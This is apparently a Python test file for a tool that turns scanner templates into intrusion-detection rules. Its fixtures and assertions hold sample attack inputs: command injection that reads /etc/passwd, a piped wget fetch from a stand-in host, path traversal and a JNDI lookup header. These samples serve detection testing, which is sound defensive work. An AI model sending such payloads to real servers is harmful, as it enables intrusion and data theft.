"""Making rules from templates: do they describe the weakness, and not only the words of the template?"""

import json

import pytest

pytest.importorskip("yaml")

from training import cves
from training.cves import Request, Signs, fill, places, raw_request, render, rules_for, tricks, weaknesses

TEMPLATE = """
id: CVE-2030-1234
info:
  name: Shop <= 1.0 - Command Injection
variables:
  word: "{{randstr}}"
http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /shop/tools/ping.cgi?host=127.0.0.1;cat+/etc/passwd&x={{word}} HTTP/1.1
        Host: {{Hostname}}
"""


@pytest.fixture
def found(tmp_path):
    (tmp_path / "http/cves/2030").mkdir(parents=True)
    (tmp_path / "http/cves/2030/CVE-2030-1234.yaml").write_text(TEMPLATE)
    (tmp_path / "http/cves/2030/CVE-2030-9999.yaml").write_text(TEMPLATE)  # nobody uses this one
    known = {"cveID": "CVE-2030-1234", "vendorProject": "Shop", "product": "Shop", "dateAdded": "2030-01-02"}
    (tmp_path / "known.json").write_text(json.dumps({"vulnerabilities": [known]}))
    return list(weaknesses(tmp_path, tmp_path / "known.json"))


def ask(line, path):
    return cves.true_for(line, [f"GET {path} HTTP/1.1\r\nHost: a\r\n\r\n".encode()]) is not None


def test_a_rule_knows_the_page_and_the_kind_of_trick(found):
    (weakness,) = found
    (made,) = rules_for(weakness, Signs())
    assert "sid:1300012341;" in made.line
    assert made.example.startswith(b"GET /shop/tools/ping.cgi?host=")
    assert ask(made.line, "/shop/tools/ping.cgi?host=8.8.8.8%7Cwget%20http://x.example/a")  # another attacker's words
    assert ask(made.line, "/shop/tools/ping.cgi?host=$(id)")
    assert not ask(made.line, "/shop/tools/ping.cgi?host=8.8.8.8")  # what the page is for
    assert not ask(made.line, "/search?host=1;id")  # another page


def test_a_sign_that_does_not_work_is_an_error(found):
    signs = Signs(attack={"CVE-2030-1234": ['http.uri; content:"/something/else";']})
    with pytest.raises(ValueError, match="doesn't notice the attack"):
        list(rules_for(found[0], signs))


def test_numbers_of_rules_fit_into_four_bytes(found):
    found[0].cve = "CVE-2030-1000486"
    assert "sid:2300004861;" in cves.head(found[0], 1, "")


@pytest.mark.parametrize(
    ("text", "filled"),
    [
        ("{{BaseURL}}/a", "/a"),
        ("/{{randstr}}.txt", "/\0.txt"),
        ("{{known}}", "abc"),
        ("{{base64('abc')}}", "YWJj"),
        ("{{url_encode('{{known}} d')}}", "abc%20d"),
        ("{{to_lower('{{randstr}}')}}.jsp", "\0.jsp"),
        ("{{md5(known)}}", "\0"),
    ],
)
def test_placeholders(text, filled):
    assert fill(text, {"known": "abc"}) == filled


def test_places():
    body = "a=1&cmd=;id"
    request = raw_request(f"POST /x?b=../../etc/passwd HTTP/1.1\nHost: a\nX-Test: ${{jndi:ldap://a}}\n\n{body}")
    assert {(place.where, place.name): tricks(place)[:1] for place in places(request) if tricks(place)} == {
        ("query", "b"): ["a path that leads outside"],
        ("header", "X-Test"): ["Java's JNDI"],
        ("form", "cmd"): ["a command"],
    }


def test_render():
    text = render(Request("POST", "/a\0b", "x=1 2", [("Content-Type", "text/plain")], "hello"))
    assert text.splitlines() == [
        b"POST /aa1b2c3d4b?x=1%202 HTTP/1.1",
        b"Host: server.example",
        b"Content-Type: text/plain",
        b"Content-Length: 5",
        b"",
        b"hello",
    ]


def test_signs_chosen_by_hand_are_complete():
    signs = cves.by_hand()
    assert len(signs.attack) > 150
    assert set(signs.worked) <= set(signs.attack) | {
        "CVE-2010-2861",
        "CVE-2018-13379",
        "CVE-2021-37415",
        "CVE-2022-46169",
        "CVE-2023-26360",
        "CVE-2023-32315",
        "CVE-2024-27199",
        "CVE-2024-57727",
        "CVE-2025-64446",
    }
